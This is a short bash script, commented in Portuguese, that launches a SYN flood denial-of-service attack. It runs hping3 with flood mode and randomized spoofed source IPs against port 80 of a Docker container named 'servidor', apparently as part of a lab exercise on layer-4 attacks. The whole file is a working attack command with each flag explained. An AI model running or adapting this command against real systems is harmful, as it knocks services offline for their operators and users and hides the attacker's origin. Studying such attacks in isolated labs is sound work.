#!/bin/bash
echo "Iniciando ataque SYN Flood (camada 4)..."

# Comando hping3 para realizar o ataque SYN Flood
# O alvo é o container 'servidor', que será resolvido pelo Docker
# -S: Envia pacotes SYN
# -p 80: Para a porta 80 (HTTP)
# --flood: Envia pacotes o mais rápido possível
# --rand-source: Utiliza endereços de IP de origem aleatórios
hping3 -S -p 80 --flood --rand-source servidor